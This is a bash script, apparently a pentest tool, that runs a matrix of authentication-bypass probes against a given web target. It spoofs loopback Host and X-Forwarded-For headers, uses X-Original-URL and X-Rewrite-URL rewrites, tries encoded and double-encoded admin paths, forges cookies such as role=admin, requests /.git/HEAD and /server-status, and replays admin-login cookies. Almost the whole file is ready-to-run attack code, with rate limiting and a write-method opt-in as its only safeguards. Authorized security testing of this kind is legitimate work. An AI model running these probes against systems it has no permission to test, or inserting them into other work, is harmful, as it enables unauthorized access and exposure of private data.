#!/usr/bin/env bash
# Bounded auth bypass probe matrix for authorized bug bounty / pentest targets.
#
# Sends a small, rate-limited set of header, path-encoding, method, cookie, and
# information-disclosure probes. Bodies stay in a temp directory; only status,
# length, body hash, location presence, and cookie counts are recorded.
# State-changing verbs (PUT/PATCH/DELETE) require --allow-write-methods.
#
#   bash bypass_probes.sh --base http://target --out workspace/t/app/analyzed/auth-bypass
set -uo pipefail
export LC_ALL=C

BASE_URL=""
OUT=""
HOST=""
ALLOW_WRITE=0
PATHS=()

usage() {
  sed -n '2,9p' "$0" | sed 's/^# \{0,1\}//'
}

while [ $# -gt 0 ]; do
  case "$1" in
    --base) BASE_URL="${2%/}"; shift 2 ;;
    --out) OUT="$2"; shift 2 ;;
    --host) HOST="$2"; shift 2 ;;
    --path) PATHS+=("$2"); shift 2 ;;
    --allow-write-methods) ALLOW_WRITE=1; shift ;;
    -h|--help) usage; exit 0 ;;
    *) echo "ERROR: unknown argument: $1" >&2; exit 2 ;;
  esac
done

case "$BASE_URL" in
  http://*|https://*) ;;
  *) echo "ERROR: --base must be http(s)://host[:port]" >&2; exit 2 ;;
esac

[ ${#PATHS[@]} -gt 0 ] || PATHS=(/admin)
: "${OUT:=auth-bypass}"
mkdir -p "$OUT/probe"
TSV="$OUT/bypass-probes.tsv"
TMP="$(mktemp -d)" || exit 2
trap 'rm -rf "$TMP"' EXIT

if [ -z "$HOST" ]; then
  HOST="$(printf '%s' "$BASE_URL" | sed -E 's#^https?://##; s#/.*$##')"
fi

if [ ! -f "$TSV" ]; then
  printf 'label\tmethod\tpath\tstatus\tbytes\tsha12\tlocation\tlogin_redirect\tcookies\tallow\n' > "$TSV"
fi

LAST_CODE="000"
LAST_BYTES="0"

probe() {
  local label="$1" method="$2" path="$3"
  shift 3
  local body="$TMP/body" hdr="$TMP/hdr"
  local code bytes sha location login_redirect set_cookie allow
  code="$(curl -sS --max-time 10 -o "$body" -D "$hdr" -w '%{http_code}' \
    -X "$method" "$@" "$BASE_URL$path" 2>/dev/null)" || code="000"
  bytes="$(wc -c < "$body" 2>/dev/null | tr -d ' ')"; : "${bytes:=0}"
  sha="$(sha256sum "$body" 2>/dev/null | cut -c1-12)"; : "${sha:=none}"
  if grep -qi '^location:' "$hdr" 2>/dev/null; then location=yes; else location=no; fi
  if grep -qi '^location:.*\(login\|signin\|sign-in\|error\)' "$hdr" 2>/dev/null; then
    login_redirect=yes
  else
    login_redirect=no
  fi
  set_cookie="$(grep -ci '^set-cookie:' "$hdr" 2>/dev/null || true)"; : "${set_cookie:=0}"
  allow="$(awk 'BEGIN{IGNORECASE=1} /^allow:/{sub(/^[Aa]llow:[[:space:]]*/,""); print; exit}' "$hdr" \
    | tr -d '\r' | tr '\t' ' ')"; : "${allow:=none}"
  printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\n' \
    "$label" "$method" "$path" "$code" "$bytes" "$sha" "$location" \
    "$login_redirect" "$set_cookie" "$allow" >> "$TSV"
  LAST_CODE="$code"
  LAST_BYTES="$bytes"
  sleep 0.2
}

seed_admin() {
  local jar="$TMP/admin.jar"
  local code names
  code="$(curl -sS --max-time 10 -c "$jar" -o /dev/null -w '%{http_code}' \
    "$BASE_URL/admin/login" 2>/dev/null)" || code="000"
  names="$(awk -F'\t' '!/^#/ && NF >= 7 {print $6}' "$jar" 2>/dev/null | sort -u | tr '\n' ',' )"
  : "${names:=none}"
  printf 'seed-admin-login\tGET\t/admin/login\t%s\t0\tnone\tyes\tno\t%s\tnone\n' \
    "$code" "$names" >> "$TSV"
  sleep 0.2
  if [ -s "$jar" ]; then
    probe "seeded-replay" GET "/admin" -b "$jar"
    probe "seeded-internal" GET "/internal/config" -b "$jar"
    probe "seeded-api-admin" GET "/api/admin" -b "$jar"
  fi
}

P="${PATHS[0]}"

probe "baseline-root" GET "/"
ROOT_CODE="$LAST_CODE"
probe "baseline-path" GET "$P"
BASE_CODE="$LAST_CODE"

probe "host-loopback" GET "$P" -H "Host: 127.0.0.1"
probe "host-localhost" GET "$P" -H "Host: localhost"
probe "xff-loopback" GET "$P" -H "X-Forwarded-For: 127.0.0.1"
probe "xff-random" GET "$P" -H "X-Forwarded-For: 203.0.113.9"
probe "x-real-ip" GET "$P" -H "X-Real-IP: 127.0.0.1"
probe "x-original-url" GET "/" -H "X-Original-URL: $P"
probe "x-rewrite-url" GET "/" -H "X-Rewrite-URL: $P"

if [ "${P:0:2}" = "/a" ] && [ ${#P} -ge 4 ]; then
  probe "encode-first" GET "/%61${P:2}"
  probe "encode-second" GET "/a%64${P:3}"
  probe "encode-third" GET "/ad%6d${P:4}"
  probe "encode-upper" GET "/%41${P:2}"
  probe "encode-double" GET "/%2561${P:2}"
fi
probe "double-slash" GET "/$P"
probe "slash-encoded" GET "/%2F${P:1}"
probe "trailing-dot" GET "$P/."
probe "trailing-slash" GET "$P/"

for method in OPTIONS TRACE HEAD; do
  probe "method-${method,,}" "$method" "$P"
done

if [ "$ALLOW_WRITE" -eq 1 ]; then
  for method in PUT PATCH DELETE; do
    probe "method-${method,,}" "$method" "$P"
  done
fi

probe "cookie-role-admin" GET "$P" -H "Cookie: role=admin"
probe "cookie-isadmin" GET "$P" -H "Cookie: isAdmin=true"
probe "cookie-admin-1" GET "$P" -H "Cookie: admin=1"
probe "cookie-is_admin-1" GET "$P" -H "Cookie: is_admin=1"
probe "cookie-user-admin" GET "$P" -H "Cookie: user=admin"

for info_path in /server-status "/server-status?auto" /server-info /.htaccess /robots.txt /.git/HEAD /status; do
  probe "info${info_path//\//_}" GET "$info_path"
done

probe "export-plain" POST "/api/export/chat" \
  -H 'Content-Type: application/json' \
  -d '{"session_id":"00000000-0000-0000-0000-000000000000"}'
probe "export-slash-encoded" POST "/api/export%2Fchat" \
  -H 'Content-Type: application/json' \
  -d '{"session_id":"00000000-0000-0000-0000-000000000000"}'

seed_admin

total=$(( $(wc -l < "$TSV") - 1 ))
ok_count=$(awk -F'\t' 'NR > 1 && $4 ~ /^[123][0-9][0-9]$/' "$TSV" | wc -l | tr -d ' ')
echo "[auth-bypass] probes=$total status_lt_400=$ok_count baseline_root=$ROOT_CODE baseline_path=$BASE_CODE tsv=$TSV"
awk -F'\t' 'NR > 1 && $4 ~ /^[123][0-9][0-9]$/ && $1 !~ /^baseline/ \
  {printf "  %s %s %s -> %s (%s bytes)\n", $1, $2, $3, $4, $5}' "$TSV" | head -n 20
